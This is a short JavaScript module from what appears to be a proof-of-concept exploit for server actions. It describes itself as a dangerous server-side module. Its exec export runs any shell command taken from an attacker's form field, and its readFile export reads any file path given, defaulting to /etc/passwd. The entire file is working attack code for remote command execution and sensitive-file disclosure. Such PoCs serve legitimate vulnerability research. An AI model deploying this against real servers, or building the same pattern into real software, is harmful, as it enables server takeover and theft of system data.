/**
 * This module represents a dangerous module that exists on the server.
 * In a real attack, this could be:
 * - An internal admin utility
 * - A module that shells out to system commands
 * - Any server-side code with dangerous exports
 * 
 * For this PoC, we demonstrate direct command execution.
 */

import { exec as execCallback } from 'node:child_process';
import { promisify } from 'node:util';

const execAsync = promisify(execCallback);

console.log('[!] dangerous-module.mjs was imported by the server');

/**
 * This export will be invoked as a server action.
 * The FormData from the attacker's request is passed as the first argument.
 * 
 * @param {FormData} formData - Attacker-controlled form data
 */
export async function exec(formData) {
    const cmd = formData.get('cmd') || 'id';
    console.log(`[!] Executing command: ${cmd}`);
    
    try {
        const { stdout, stderr } = await execAsync(cmd);
        console.log('[!] Command output:', stdout);
        if (stderr) console.error('[!] Command stderr:', stderr);
        return { success: true, output: stdout, error: stderr };
    } catch (error) {
        console.error('[!] Command failed:', error.message);
        return { success: false, error: error.message };
    }
}

/**
 * Alternative export that demonstrates reading sensitive files
 */
export async function readFile(formData) {
    const fs = await import('node:fs/promises');
    const path = formData.get('path') || '/etc/passwd';
    console.log(`[!] Reading file: ${path}`);
    
    try {
        const content = await fs.readFile(path, 'utf-8');
        console.log('[!] File content:', content.substring(0, 200));
        return { success: true, content };
    } catch (error) {
        console.error('[!] Failed to read file:', error.message);
        return { success: false, error: error.message };
    }
}
